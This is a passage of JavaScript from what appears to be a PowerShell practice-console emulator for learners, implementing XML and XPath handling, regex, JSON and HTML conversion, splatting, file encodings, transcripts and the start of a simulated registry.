        if (typeof process !== 'undefined' && process.env.PSDEBUG) console.log(e2 && e2.stack); this.emitText('The practice console hit a problem running this line: ' + (e2 && e2.message ? e2.message : e2), 'err');
        break;
      }
    }
    if (this._pendingHistory) {
      this.history = this.history || [];
      this.historyId = (this.historyId || 0) + 1;
      this.history.push({ __type: 'HistoryInfo', Id: this.historyId, CommandLine: this._pendingHistory, ExecutionStatus: 'Completed', StartExecutionTime: new Date(), EndExecutionTime: new Date() });
      this._pendingHistory = null;
    }
    // tidy: collapse runs of blank lines
    var tidy = [];
    this.out.forEach(function (l) { if (l.text === '' && tidy.length && tidy[tidy.length - 1].text === '' && l.cls !== 'clear') return; tidy.push(l); });
    while (tidy.length && tidy[0].text === '' && tidy[0].cls !== 'clear') tidy.shift();
    while (tidy.length && tidy[tidy.length - 1].text === '') tidy.pop();
    return tidy;
  };
  Session.prototype.prompt = function () { return 'PS ' + this.cwd + '> '; };

  // Lists used by tab completion and the "What this does" pane.
  Session.prototype.variableNames = function () {
    return Object.keys(this.vars).filter(function (k) { return k.indexOf('env:') !== 0; });
  };
  Session.prototype.envNames = function () {
    return Object.keys(this.vars).filter(function (k) { return k.indexOf('env:') === 0; }).map(function (k) { return k.substr(4); });
  };
  Session.prototype.snapshot = function () {
    var files = {}, fs = this.fs;
    Object.keys(fs).forEach(function (k) { var n = fs[k]; files[k] = { type: n.type, path: n.path, content: n.content, size: n.size }; });
    var svcs = {};
    this.services.forEach(function (s) { svcs[s.Name] = s.Status; });
    return { files: files, services: svcs, cwd: this.cwd, vars: Object.keys(this.vars).filter(function (k) { return k.indexOf('env:') !== 0; }) };
  };


  // ======================================================================
  //  Month 2 (Intermediate) additions: XML, JSON, transcripts, registry,
  //  credentials and secrets, scheduled tasks, modules, a lab web API,
  //  [regex], file encodings and splatting.
  // ======================================================================

  // ---- XML -------------------------------------------------------------
  function xmlUnesc(s) { return s.replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&apos;/g, "'").replace(/&amp;/g, '&'); }
  function xmlEsc(s, attr) { s = String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'); return attr ? s.replace(/"/g, '&quot;') : s; }
  function xmlNode(name, parent) { return { __type: 'XmlElement', __xml: true, __name: name, __attrs: [], __kids: [], __text: null, __parent: parent || null }; }
  function parseXml(src) {
    var doc = { __type: 'XmlDocument', __xml: true, __doc: true, __kids: [], __decl: null, __parent: null }, stack = [doc], i = 0, n = src.length;
    function fail(msg) { throw new PSError('Cannot convert value to type "System.Xml.XmlDocument". Error: "' + msg + '"'); }
    while (i < n) {
      if (src[i] === '<') {
        if (src.substr(i, 5) === '<?xml') { var de = src.indexOf('?>', i); if (de < 0) fail('The XML declaration is not closed.'); doc.__decl = src.substring(i, de + 2); i = de + 2; continue; }
        if (src.substr(i, 4) === '<!--') { var ce = src.indexOf('-->', i); if (ce < 0) fail('A comment is not closed.'); i = ce + 3; continue; }
        if (src[i + 1] === '/') {
          var ee = src.indexOf('>', i), nm = src.substring(i + 2, ee).trim(), top = stack[stack.length - 1];
          if (top.__doc || top.__name !== nm) fail("The '" + (top.__name || '') + "' start tag does not match the end tag of '" + nm + "'.");
          stack.pop(); i = ee + 1; continue;
        }
        var m = /^<([A-Za-z_][\w.:-]*)((?:\s+[\w.:-]+\s*=\s*(?:"[^"]*"|'[^']*'))*)\s*(\/?)>/.exec(src.substring(i));
        if (!m) fail('Data at the root level is invalid. Line 1, position ' + (i + 1) + '.');
        var parent = stack[stack.length - 1], el = xmlNode(m[1], parent.__doc ? null : parent);
        el.__ownerDoc = doc;
        var am, are = /([\w.:-]+)\s*=\s*(?:"([^"]*)"|'([^']*)')/g;
        while ((am = are.exec(m[2]))) el.__attrs.push([am[1], xmlUnesc(am[2] !== undefined ? am[2] : am[3])]);
        if (parent.__doc && parent.__kids.length) fail('There are multiple root elements.');
        parent.__kids.push(el);
        if (!m[3]) stack.push(el);
        i += m[0].length; continue;
      }
      var lt = src.indexOf('<', i); if (lt < 0) lt = n;
      var txt = src.substring(i, lt), topEl = stack[stack.length - 1];
      if (txt.trim()) { if (topEl.__doc) fail('Data at the root level is invalid.'); topEl.__text = (topEl.__text || '') + xmlUnesc(txt.trim()); }
      i = lt;
    }
    if (stack.length > 1) fail("Unexpected end of file. The following elements are not closed: " + stack.slice(1).map(function (s) { return s.__name; }).join(', ') + '.');
    if (!doc.__kids.length) fail('Root element is missing.');
    return doc;
  }
  function xmlOuter(node, indent, level) {
    if (node.__doc) return (node.__decl ? node.__decl + (indent ? '\n' : '') : '') + node.__kids.map(function (k) { return xmlOuter(k, indent, 0); }).join(indent ? '\n' : '');
    var pad = indent ? new Array(level + 1).join('  ') : '';
    var open = '<' + node.__name + node.__attrs.map(function (a) { return ' ' + a[0] + '="' + xmlEsc(a[1], true) + '"'; }).join('');
    if (!node.__kids.length && (node.__text === null || node.__text === '')) return pad + open + ' />';
    if (!node.__kids.length) return pad + open + '>' + xmlEsc(node.__text) + '</' + node.__name + '>';
    var inner = node.__kids.map(function (k) { return xmlOuter(k, indent, level + 1); }).join(indent ? '\n' : '');
    return pad + open + '>' + (indent ? '\n' : '') + inner + (indent ? '\n' + pad : '') + '</' + node.__name + '>';
  }
  function xmlInnerText(node) { return (node.__text || '') + (node.__kids || []).map(xmlInnerText).join(''); }
  function xmlSimple(node) { return !node.__kids.length && !node.__attrs.length; }
  function xmlKeys(o) {
    if (o.__doc) return o.__kids.map(function (k) { return k.__name; });
    var keys = o.__attrs.map(function (a) { return a[0]; });
    o.__kids.forEach(function (k) { if (keys.indexOf(k.__name) < 0) keys.push(k.__name); });
    if (!keys.length && o.__text !== null) keys.push('#text');
    return keys;
  }
  function xmlGet(o, name) {
    var ln = name.toLowerCase();
    if (!o.__doc) for (var a = 0; a < o.__attrs.length; a++) if (o.__attrs[a][0].toLowerCase() === ln) return o.__attrs[a][1];
    var kids = o.__kids.filter(function (k) { return k.__name.toLowerCase() === ln; });
    if (kids.length) { var vals = kids.map(function (k) { return xmlSimple(k) ? (k.__text || '') : k; }); return vals.length === 1 ? vals[0] : vals; }
    switch (ln) {
      case 'outerxml': return xmlOuter(o, false, 0);
      case 'innerxml': return o.__doc ? xmlOuter(o, false, 0) : (o.__kids.length ? o.__kids.map(function (k) { return xmlOuter(k, false, 0); }).join('') : xmlEsc(o.__text || ''));
      case 'innertext': case '#text': return o.__doc ? xmlInnerText(o.__kids[0]) : xmlInnerText(o);
      case 'name': case 'localname': return o.__doc ? '#document' : o.__name;
      case 'documentelement': return o.__doc ? o.__kids[0] : null;
      case 'childnodes': return o.__kids.slice();
      case 'parentnode': return o.__parent || o.__ownerDoc || null;
      case 'hasattributes': return !o.__doc && o.__attrs.length > 0;
      case 'attributes': return o.__doc ? null : o.__attrs.map(function (x) { return { __type: 'PSCustomObject', Name: x[0], Value: x[1] }; });
      case 'count': return 1;
    }
    return null;
  }
  function xmlSet(o, name, val) {
    var ln = name.toLowerCase();
    for (var a = 0; a < (o.__attrs || []).length; a++) if (o.__attrs[a][0].toLowerCase() === ln) { o.__attrs[a][1] = toStr(val); return; }
    var kid = (o.__kids || []).filter(function (k) { return k.__name.toLowerCase() === ln; })[0];
    if (kid && !kid.__kids.length) { kid.__text = toStr(val); return; }
    if (ln === 'innertext' && !o.__doc) { o.__kids = []; o.__text = toStr(val); return; }
    throw new PSError("The property '" + name + "' cannot be found on this object. Verify that the property exists and can be set.");
  }
  function xpathSelect(ctx, path) {
    var doc = ctx.__doc ? ctx : ctx.__ownerDoc, cur, steps = [], m, re = /(\/\/|\/)?([\w.:*-]+|\.\.|\.)((?:\[[^\]]*\])*)/g;
    path = String(path).trim();
    if (path.charAt(0) === '/') cur = [doc]; else cur = [ctx];
    while ((m = re.exec(path))) steps.push({ deep: m[1] === '//', name: m[2], preds: m[3] });
    if (!steps.length) throw new PSError("Exception calling \"SelectSingleNode\": \"'" + path + "' has an invalid token.\"");
    steps.forEach(function (st, idx) {
      var next = [];
      cur.forEach(function (node) {
        if (st.name === '.') { next.push(node); return; }
        if (st.name === '..') { var pp = node.__parent || (node.__doc ? null : doc); if (pp) next.push(pp); return; }
        var pool = [];
        if (st.deep) { (function walk(nd) { nd.__kids.forEach(function (k) { pool.push(k); walk(k); }); })(node); }
        else pool = node.__kids;
        pool.forEach(function (k) { if (st.name === '*' || k.__name === st.name) next.push(k); });
      });
      var pr, pre = /\[\s*(?:@([\w.:-]+)\s*(?:=\s*(?:'([^']*)'|"([^"]*)"))?|(\d+)|([\w.:-]+)\s*=\s*(?:'([^']*)'|"([^"]*)"))\s*\]/g;
      while ((pr = pre.exec(st.preds))) {
        if (pr[4]) { var ix = Number(pr[4]) - 1; next = next[ix] ? [next[ix]] : []; continue; }
        if (pr[1]) { var an = pr[1], av = pr[2] !== undefined ? pr[2] : pr[3]; next = next.filter(function (nd) { return nd.__attrs.some(function (x) { return x[0] === an && (av === undefined || x[1] === av); }); }); continue; }
        var cn = pr[5], cv = pr[6] !== undefined ? pr[6] : pr[7];
        next = next.filter(function (nd) { return nd.__kids.some(function (k) { return k.__name === cn && (k.__text || '') === cv; }); });
      }
      cur = next;
    });
    return cur;
  }
  function xmlMethod(session, o, n, args) {
    switch (n) {
      case 'selectsinglenode': return xpathSelect(o, toStr(args[0]))[0] || null;
      case 'selectnodes': return xpathSelect(o, toStr(args[0]));
      case 'getattribute': { var g = (o.__attrs || []).filter(function (x) { return x[0] === toStr(args[0]); })[0]; return g ? g[1] : ''; }
      case 'setattribute': { var s = (o.__attrs || []).filter(function (x) { return x[0] === toStr(args[0]); })[0]; if (s) s[1] = toStr(args[1]); else o.__attrs.push([toStr(args[0]), toStr(args[1])]); return null; }
      case 'removeattribute': o.__attrs = o.__attrs.filter(function (x) { return x[0] !== toStr(args[0]); }); return null;
      case 'hasattribute': return (o.__attrs || []).some(function (x) { return x[0] === toStr(args[0]); });
      case 'createelement': { var ne = xmlNode(toStr(args[0]), null); ne.__ownerDoc = o.__doc ? o : o.__ownerDoc; return ne; }
      case 'appendchild': { var c = args[0]; if (!c || !c.__xml) throw new PSError('AppendChild needs an XML node.'); c.__parent = o.__doc ? null : o; o.__kids.push(c); return c; }
      case 'removechild': { var rc = args[0]; o.__kids = o.__kids.filter(function (k) { return k !== rc; }); return rc; }
      case 'clone': case 'clonenode': return parseXml(xmlOuter(o.__doc ? o : o, false, 0)).__kids[0];
      case 'save': {
        var p = toStr(args[0]);
        session.writeFile(p, xmlOuter(o.__doc ? o : o, true, 0).replace(/\n/g, '\r\n') + '\r\n', false);
        var nd = session.node(p); if (nd) nd.enc = 'utf8bom';
        return null;
      }
      case 'load': { var ld = session.node(toStr(args[0])); if (!ld) throw new PSError('Exception calling "Load": "Could not find file \'' + session.resolvePath(toStr(args[0])) + '\'."'); var fresh = parseXml(ld.content); o.__kids = fresh.__kids; o.__decl = fresh.__decl; o.__kids.forEach(function (k) { k.__ownerDoc = o; }); return null; }
      case 'tostring': return o.__doc ? 'System.Xml.XmlDocument' : o.__name;
    }
    throw new PSError("Method invocation failed because [System.Xml." + (o.__doc ? 'XmlDocument' : 'XmlElement') + "] does not contain a method named '" + n + "'.");
  }
  // hook XML nodes into property access, assignment, display and text
  var _getProp = getProp, _setProp = setProp, _propKeys = propKeys, _toStr = toStr;
  getProp = function (o, name) {
    if (o && o.__xml && !isArr(o)) return xmlGet(o, name);
    if (o && typeof o === 'object' && !isArr(o) && !isDate(o) && /^psobject$/i.test(name)) {
      var keys = o.__hash ? Object.keys(o.__data).map(function (k) { return o.__keys[k]; }) : (o.__selected || propKeys(o));
      return { __type: 'PSCustomObject', TypeNames: [typeName(o)], Properties: keys.map(function (k) { return { __type: 'PSCustomObject', Name: k, Value: _getProp(o, k), MemberType: 'NoteProperty', IsSettable: true }; }) };
    }
    return _getProp(o, name);
  };
  setProp = function (o, name, val) { if (o && o.__xml) return xmlSet(o, name, val); return _setProp(o, name, val); };
  propKeys = function (o) { if (o && o.__xml) return xmlKeys(o); return _propKeys(o); };
  toStr = function (v) {
    if (v && v.__xml) return v.__doc ? '#document' : (xmlSimple(v) ? (v.__text || '') : v.__name);
    if (v && v.__type === 'SecureString') return 'System.Security.SecureString';
    if (v && v.__type === 'PSCredential') return 'System.Management.Automation.PSCredential';
    if (v && v.__type === 'RegexMatch') return v.Value;
    return _toStr(v);
  };
  TYPENAMES.XmlElement = 'System.Xml.XmlElement'; TYPENAMES.XmlDocument = 'System.Xml.XmlDocument'; TYPENAMES.SecureString = 'System.Security.SecureString';
  TYPENAMES.PSCredential = 'System.Management.Automation.PSCredential'; TYPENAMES.RegexMatch = 'System.Text.RegularExpressions.Match';
  TYPENAMES.ScheduledTask = 'Microsoft.Management.Infrastructure.CimInstance#Root/Microsoft/Windows/TaskScheduler/MSFT_ScheduledTask';
  TYPENAMES.WebResponse = 'Microsoft.PowerShell.Commands.HtmlWebResponseObject';
  DEFAULT_PROPS.ScheduledTask = ['TaskPath', 'TaskName', 'State'];
  DEFAULT_PROPS.PSCredential = ['UserName', 'Password'];
  DEFAULT_PROPS.RegexMatch = ['Groups', 'Success', 'Name', 'Captures', 'Index', 'Length', 'Value'];
  LIST_TYPES.RegexMatch = LIST_TYPES.RegexMatch || ['Groups', 'Success', 'Name', 'Captures', 'Index', 'Length', 'Value'];

  var _cast = Session.prototype.cast;
  Session.prototype.cast = function (type, v) {
    var t = type.toLowerCase().replace(/^system\./, '');
    if (t === 'xml' || t === 'xml.xmldocument') {
      if (v && v.__xml) return v;
      var src = isArr(v) ? v.map(toStr).join('\n') : toStr(v);
      return parseXml(src);
    }
    if (t === 'regex') return new RegExp(toStr(v));
    if (t === 'char') { if (typeof v === 'number') return String.fromCharCode(v); var cs = toStr(v); if (cs.length !== 1) throw new PSError('Cannot convert value "' + cs + '" to type "System.Char". Error: "String must be exactly one character long."'); return cs; }
    if (t === 'char[]') return toStr(v).split('');
    return _cast.call(this, type, v);
  };

  // methods on the new kinds of object
  var _callMethod = Session.prototype.callMethod;
  Session.prototype.callMethod = function (e) {
    if (!(e.o.t === 'static' || (e.o.t === 'member' && e.o.o.t === 'typelit'))) {
      var self = this, n = e.name.toLowerCase(), o = this.evalExpr(e.o);
      if (o && o.__xml) return xmlMethod(this, o, n, e.args.map(function (a) { return self.evalExpr(a); }));
      if (o && o.__type === 'PSCredential' && n === 'getnetworkcredential') return { __type: 'PSCustomObject', UserName: o.UserName.split('\\').pop(), Domain: o.UserName.indexOf('\\') > 0 ? o.UserName.split('\\')[0] : '', Password: o.Password.__plain };
      if (o && o.__type === 'SecureString' && n === 'dispose') return null;
      if (o && o.__type === 'RegexMatch' && n === 'tostring') return o.Value;
    }
    return _callMethod.call(this, e);
  };

  // ---- [regex] -----------------------------------------------------------
  function regexMatchObj(m) {
    var groups = []; for (var g = 0; g < m.length; g++) groups.push({ __type: 'PSCustomObject', Name: String(g), Success: m[g] !== undefined, Value: m[g] === undefined ? '' : m[g], Index: g === 0 ? m.index : m.index + (m[0].indexOf(m[g]) < 0 ? 0 : m[0].indexOf(m[g])) });
    if (m.groups) Object.keys(m.groups).forEach(function (k) { groups.push({ __type: 'PSCustomObject', Name: k, Success: m.groups[k] !== undefined, Value: m.groups[k] || '', Index: 0 }); });
    return { __type: 'RegexMatch', Groups: groups, Success: true, Name: '0', Captures: [m[0]], Index: m.index, Length: m[0].length, Value: m[0] };
  }
  function psRegex(p, flags) {
    var src = toStr(p).replace(/\(\?<([A-Za-z]\w*)>/g, '(?<$1>');
    try { return new RegExp(src, flags); } catch (ex) { throw new PSError('Invalid regular expression pattern: ' + toStr(p) + '.'); }
  }
  var _staticMember = Session.prototype.staticMember;
  Session.prototype.staticMember = function (type, name) {
    var t = type.toLowerCase().replace(/^system\./, '').replace(/^text\.regularexpressions\./, ''), n = name.toLowerCase();
    if (t === 'regex') {
      if (n === 'matches') return { __type: 'StaticMethod', fn: function (s, p) { var re = psRegex(p, 'gi'), out = [], m; s = toStr(s); while ((m = re.exec(s))) { out.push(regexMatchObj(m)); if (m[0] === '') re.lastIndex++; } return out; } };
      if (n === 'match') return { __type: 'StaticMethod', fn: function (s, p) { var m = psRegex(p, 'i').exec(toStr(s)); return m ? regexMatchObj(m) : { __type: 'RegexMatch', Groups: [], Success: false, Name: '0', Captures: [], Index: 0, Length: 0, Value: '' }; } };
      if (n === 'ismatch') return { __type: 'StaticMethod', fn: function (s, p) { return psRegex(p, 'i').test(toStr(s)); } };
      if (n === 'escape') return { __type: 'StaticMethod', fn: function (s) { return toStr(s).replace(/[.*+?^${}()|[\]\\#\s]/g, function (c) { return c === ' ' ? '\\ ' : '\\' + c; }); } };
      if (n === 'replace') return { __type: 'StaticMethod', fn: function (s, p, r) { return toStr(s).replace(psRegex(p, 'gi'), toStr(r)); } };
      if (n === 'split') return { __type: 'StaticMethod', fn: function (s, p) { return toStr(s).split(psRegex(p, 'i')); } };
    }
    if (t === 'io.file' && (n === 'readalllines' || n === 'readalltext')) { var sf = this; return { __type: 'StaticMethod', fn: function (p) { var nd = sf.node(toStr(p)); if (!nd) throw new PSError('Exception calling "' + name + '": "Could not find file \'' + sf.resolvePath(toStr(p)) + '\'."'); return n === 'readalltext' ? nd.content : nd.content.replace(/\r\n/g, '\n').replace(/\n$/, '').split('\n'); } }; }
    if (t === 'management.automation.pscredential' && n === 'empty') return null;
    return _staticMember.call(this, type, name);
  };

  var _gci = COMMANDS['get-childitem'].impl;
  COMMANDS['get-childitem'].impl = function (b, input, ctx) {
    var res = _gci.call(this, b, input, ctx);
    if (b.has('DnsName')) { var re = wildToRe(b.get('DnsName')); res = toArr(res).filter(function (c) { return c.__type !== 'Cert' || toArr(c.DnsNameList).some(function (d) { return re.test(toStr(d)); }); }); }
    if (b.sw('SSLServerAuthentication')) res = toArr(res).filter(function (c) { return c.__type !== 'Cert' || toArr(c.EnhancedKeyUsageList).some(function (u) { return /Server Authentication/.test(toStr(u)); }); });
    return res;
  };

  // ConvertTo-Html with -Fragment, -Head, -Body and -PostContent, and with no pipeline input
  def('ConvertTo-Html', 'Turns objects into HTML text: a whole page, or with -Fragment just the table.', function (b, input) {
    var items = input ? flat(input).filter(function (x) { return x !== null && x !== undefined; }) : [];
    var props = selectProps(this, b, 0); props = props ? props.map(function (p) { return typeof p === 'object' ? p.label : p; }) : (items.length && isObj(items[0]) ? (items[0].__selected || propsFor(items[0])) : ['*']);
    var esc = function (t) { return toStr(t).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'); };
    var table = [];
    if (items.length) {
      if (!isObj(items[0])) { table.push('<table>', '<colgroup><col/></colgroup>', '<tr><th>*</th></tr>'); items.forEach(function (o) { table.push('<tr><td>' + esc(o) + '</td></tr>'); }); table.push('</table>'); }
      else {
        table.push('<table>', '<colgroup>' + props.map(function () { return '<col/>'; }).join('') + '</colgroup>', '<tr>' + props.map(function (p) { return '<th>' + esc(p) + '</th>'; }).join('') + '</tr>');
        items.forEach(function (o) { table.push('<tr>' + props.map(function (p) { return '<td>' + esc(cellStr(getProp(o, p))) + '</td>'; }).join('') + '</tr>'); });
        table.push('</table>');
      }
    }
    if (b.sw('Fragment')) return (b.has('PreContent') ? [toStr(b.get('PreContent'))] : []).concat(table).concat(b.has('PostContent') ? [toStr(b.get('PostContent'))] : []);
    var title = toStr(b.get('Title') || 'HTML TABLE');
    var lines = ['<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN"  "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">', '<html xmlns="http://www.w3.org/1999/xhtml">', '<head>'];
    if (b.has('Head')) lines = lines.concat(toArr(b.get('Head')).map(toStr)); else lines.push('<title>' + esc(title) + '</title>');
    lines.push('</head><body>');
    if (b.has('Body')) lines = lines.concat(toArr(b.get('Body')).map(toStr));
    if (b.has('PreContent')) lines.push(toStr(b.get('PreContent')));
    lines = lines.concat(table);
    if (b.has('PostContent')) lines.push(toStr(b.get('PostContent')));
    lines.push('</body></html>');
    return lines;
  });

  // ---- splatting: Command @params ------------------------------------------
  Session.prototype.expandSplats = function (el) {
    if (!el.args.some(function (a) { return a.splat; })) return el;
    var self = this, args = [];
    el.args.forEach(function (a) {
      if (!a.splat) { args.push(a); return; }
      var v = self.getVar(a.splat);
      if (v && v.__hash) Object.keys(v.__data).forEach(function (k) { var val = v.__data[k]; args.push(val === true ? { name: v.__keys[k], value: { t: 'bool', v: true } } : { name: v.__keys[k], value: { t: 'lit', v: val } }); });
      else if (v !== null && v !== undefined) toArr(v).forEach(function (x) { args.push({ name: null, value: { t: 'lit', v: x } }); });
      else throw new PSError('The variable $' + a.splat + ' is empty, so there is nothing to splat. Splatting needs a hashtable, like $params = @{ Name = \'Spooler\' }.');
    });
    var copy = {}; for (var k in el) copy[k] = el[k]; copy.args = args; return copy;
  };
  var _runCommand = Session.prototype.runCommand;
  Session.prototype.runCommand = function (el, input, isFirst) { return _runCommand.call(this, this.expandSplats(el), input, isFirst); };
  var _evalExpr = Session.prototype.evalExpr;
  Session.prototype.evalExpr = function (e) { if (e && e.t === 'lit') return e.v; return _evalExpr.call(this, e); };

  // ---- JSON ---------------------------------------------------------------
  function fromJsonVal(v) {
    if (Array.isArray(v)) return v.map(fromJsonVal);
    if (v && typeof v === 'object') { var o = { __type: 'PSCustomObject' }; Object.keys(v).forEach(function (k) { o[k] = fromJsonVal(v[k]); }); return o; }
    return v;
  }
  def('ConvertFrom-Json', 'Turns JSON text into objects you can read and change.', function (b, input) {
    var text = b.has('InputObject') ? toStr(b.get('InputObject')) : flat(input === null ? toArr(b.get('', 0)) : input).map(toStr).join('\n');
    var parsed;
    try { parsed = JSON.parse(text); } catch (ex) { throw new PSError('ConvertFrom-Json : Invalid JSON primitive. Check the text is valid JSON: quotes round every name, no comma after the last item.'); }
    return Array.isArray(parsed) ? [fromJsonVal(parsed)] : fromJsonVal(parsed);
  });
  function toJsonVal(v, depth, max) {
    if (v === null || v === undefined) return null;
    if (typeof v === 'string' || typeof v === 'number' || typeof v === 'boolean') return v;
    if (isDate(v)) return '\\/Date(' + v.getTime() + ')\\/';
    if (isArr(v)) return depth > max ? toStr(v) : v.map(function (x) { return toJsonVal(x, depth + 1, max); });
    if (depth > max) return toStr(v);
    var out = [];
    if (v.__hash) Object.keys(v.__data).forEach(function (k) { out.push([v.__keys[k], toJsonVal(v.__data[k], depth + 1, max)]); });
    else (v.__selected || propKeys(v)).forEach(function (k) { out.push([k, toJsonVal(getProp(v, k), depth + 1, max)]); });
    return { __pairs: out };
  }
  function jsonText(v, compress, col) {
    if (v === null) return 'null';
    if (typeof v === 'string') return JSON.stringify(v).replace(/\\\\\/Date/g, '\\/Date').replace(/\)\\\\\//g, ')\\/');
    if (typeof v === 'number' || typeof v === 'boolean') return String(v);
    var pad = function (k) { return new Array(k + 1).join(' '); };
    if (Array.isArray(v)) {
      if (compress) return '[' + v.map(function (x) { return jsonText(x, true, 0); }).join(',') + ']';
      if (!v.length) return '[\n\n' + pad(col) + ']';
      return '[\n' + v.map(function (x) { return pad(col + 4) + jsonText(x, false, col + 4); }).join(',\n') + '\n' + pad(col) + ']';
    }
    if (compress) return '{' + v.__pairs.map(function (p) { return JSON.stringify(p[0]) + ':' + jsonText(p[1], true, 0); }).join(',') + '}';
    if (!v.__pairs.length) return '{\n\n' + pad(col) + '}';
    return '{\n' + v.__pairs.map(function (p) { var head = pad(col + 4) + JSON.stringify(p[0]) + ':  '; return head + jsonText(p[1], false, head.length); }).join(',\n') + '\n' + pad(col) + '}';
  }
  def('ConvertTo-Json', 'Turns objects into JSON text.', function (b, input) {
    var items = b.has('InputObject') ? toArr(b.get('InputObject')) : flat(input || []);
    var max = b.has('Depth') ? Number(b.get('Depth')) : 2, compress = b.sw('Compress');
    var val = items.length === 1 && !b.has('AsArray') ? toJsonVal(items[0], 0, max) : items.map(function (x) { return toJsonVal(x, 1, max); });
    return jsonText(val, compress, 0);
  });

  // ---- file encodings ---------------------------------------------------------
  var ENC_BYTES = { utf8bom: [239, 187, 191], unicode: [255, 254], bigendianunicode: [254, 255] };
  function encName(s, dflt) {
    var e = toStr(s || dflt).toLowerCase();
    if (e === 'utf8') return 'utf8bom'; if (e === 'unicode' || e === 'utf16') return 'unicode'; if (e === 'default' || e === 'ascii' || e === 'oem' || e === 'string') return 'ansi';
    if (e === 'utf8nobom') throw new PSError("Cannot bind parameter 'Encoding'. UTF8NoBOM only exists in PowerShell 7. In Windows PowerShell 5.1, -Encoding UTF8 always adds a BOM.");
    return e;
  }
  ['out-file', 'set-content', 'add-content', 'export-csv'].forEach(function (cn) {
    var orig = COMMANDS[cn].impl;
    COMMANDS[cn].impl = function (b, input, ctx) {
      var path = b.get('FilePath', 0); if (path === undefined) path = b.get('Path', 0); if (path === undefined) path = b.get('LiteralPath');
      var existed = path !== undefined && this.node(path);
      var oldEnc = existed ? existed.enc : null;
      var res = orig.call(this, b, input, ctx);
      var nd = path !== undefined ? this.node(path) : null;
      if (nd && !b.sw('WhatIf')) {
        var appending = cn === 'add-content' || b.sw('Append');
        if (b.has('Encoding')) nd.enc = encName(b.get('Encoding'));
        else if (appending && oldEnc) nd.enc = oldEnc;
        else nd.enc = cn === 'out-file' ? 'unicode' : 'ansi';
      }
      return res;
    };
  });
  var _getContent = COMMANDS['get-content'].impl;
  COMMANDS['get-content'].impl = function (b, input, ctx) {
    if (b.has('Encoding') && /^byte$/i.test(toStr(b.get('Encoding')))) {
      var nd = this.node(b.get('Path', 0));
      if (!nd) throw new PSError("Get-Content : Cannot find path '" + this.resolvePath(b.get('Path', 0)) + "' because it does not exist.");
      var bytes = (ENC_BYTES[nd.enc] || []).slice(), txt = nd.content;
      for (var i = 0; i < txt.length && bytes.length < 4096; i++) { var c = txt.charCodeAt(i); if (nd.enc === 'unicode') { bytes.push(c & 255, c >> 8); } else bytes.push(c & 255); }
      var cnt = b.has('TotalCount') ? Number(b.get('TotalCount')) : (b.has('First') ? Number(b.get('First')) : bytes.length);
      return bytes.slice(0, cnt);
    }
    if (b.has('Encoding')) encName(b.get('Encoding'));
    return _getContent.call(this, b, input, ctx);
  };

  // ---- transcripts --------------------------------------------------------------
  function stamp(d) { var p2 = function (x) { return ('0' + x).slice(-2); }; return d.getFullYear() + p2(d.getMonth() + 1) + p2(d.getDate()) + p2(d.getHours()) + p2(d.getMinutes()) + p2(d.getSeconds()); }
  def('Start-Transcript', 'Starts recording everything typed and shown in this window to a text file.', function (b) {
    if (this.transcript) throw new PSError('Start-Transcript : Transcription has already been started. Use the Stop-Transcript command to stop transcription.');
    var path = b.get('Path', 0);
    if (path === undefined) path = b.get('LiteralPath');
    if (path === undefined) path = this.home + '\\Documents\\PowerShell_transcript.' + COMPUTER + '.' + Math.random().toString(36).substr(2, 8) + '.' + stamp(new Date()) + '.txt';
    path = this.resolvePath(toStr(path));
    var head = ['**********************', 'Windows PowerShell transcript start', 'Start time: ' + stamp(new Date()), 'Username: LAB\\' + this.user, 'RunAs User: LAB\\' + this.user,
      'Configuration Name: ', 'Machine: ' + COMPUTER + ' (Microsoft Windows NT 10.0.20348.0)', 'Host Application: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\PowerShell_ISE.exe',
      'Process ID: 4812', 'PSVersion: 5.1.20348.2849', '**********************'];
    var prev = b.sw('Append') && this.node(path) ? this.node(path).content.replace(/\r\n/g, '\n').replace(/\n$/, '').split('\n') : [];
    this.emitText('Transcript started, output file is ' + path);
    this.transcript = { path: path, lines: prev.concat(head).concat(['Transcript started, output file is ' + path]), mark: this.out.length };
    return [];
  });
  def('Stop-Transcript', 'Stops the transcript and saves the file.', function () {
    if (!this.transcript) throw new PSError('Stop-Transcript : An error occurred stopping transcription: The host is not currently transcribing.');
    var t = this.transcript; this.transcript = null;
    if (t.mark !== null && t.mark !== undefined) this.out.slice(t.mark).forEach(function (l) { if (l.cls !== 'clear') t.lines.push(l.text); });
    t.lines.push( '**********************', 'Windows PowerShell transcript end', 'End time: ' + stamp(new Date()), '**********************');
    this.writeFile(t.path, t.lines.join('\r\n') + '\r\n', false);
    var nd = this.node(t.path); if (nd) nd.enc = 'utf8bom';
    this.emitText('Transcript stopped, output file is ' + t.path);
    return [];
  });
  var _run = Session.prototype.run;
  Session.prototype.run = function (code) {
    var t = this.transcript;
    if (t) {
      var lines = String(code).replace(/\s+$/, '').split('\n');
      t.lines.push('PS ' + this.cwd + '> ' + lines[0]);
      lines.slice(1).forEach(function (l) { t.lines.push('>> ' + l); });
      t.mark = 0;
    }
    var out = _run.call(this, code);
    var t2 = this.transcript;
    if (t2 && t2.mark !== null && t2.mark !== undefined) {
      // this.out holds everything this run showed; tidy away the blank runs the same way the output does
      var raw = this.out.slice(t2.mark), prevBlank = false;
      raw.forEach(function (l) { if (l.cls === 'clear') return; var blank = l.text === ''; if (blank && prevBlank) return; prevBlank = blank; t2.lines.push(l.text); });
      t2.mark = null;
    }
    return out;
  };

  // ---- registry ------------------------------------------------------------------
  function regKey(p) {
    var s = toStr(p).replace(/^Microsoft\.PowerShell\.Core\\Registry::/i, '').replace(/^HKEY_LOCAL_MACHINE/i, 'HKLM:').replace(/^HKEY_CURRENT_USER/i, 'HKCU:');
    s = s.replace(/^(HKLM|HKCU):\\?/i, function (m, d) { return d.toUpperCase() + ':\\'; }).replace(/\\+$/, '');
    return s;
  }
  Session.prototype.registry = function () {
    if (this._reg) return this._reg;
    var r = {};
    function key(p, vals) { r[p.toLowerCase()] = { path: p, values: vals || [] }; }
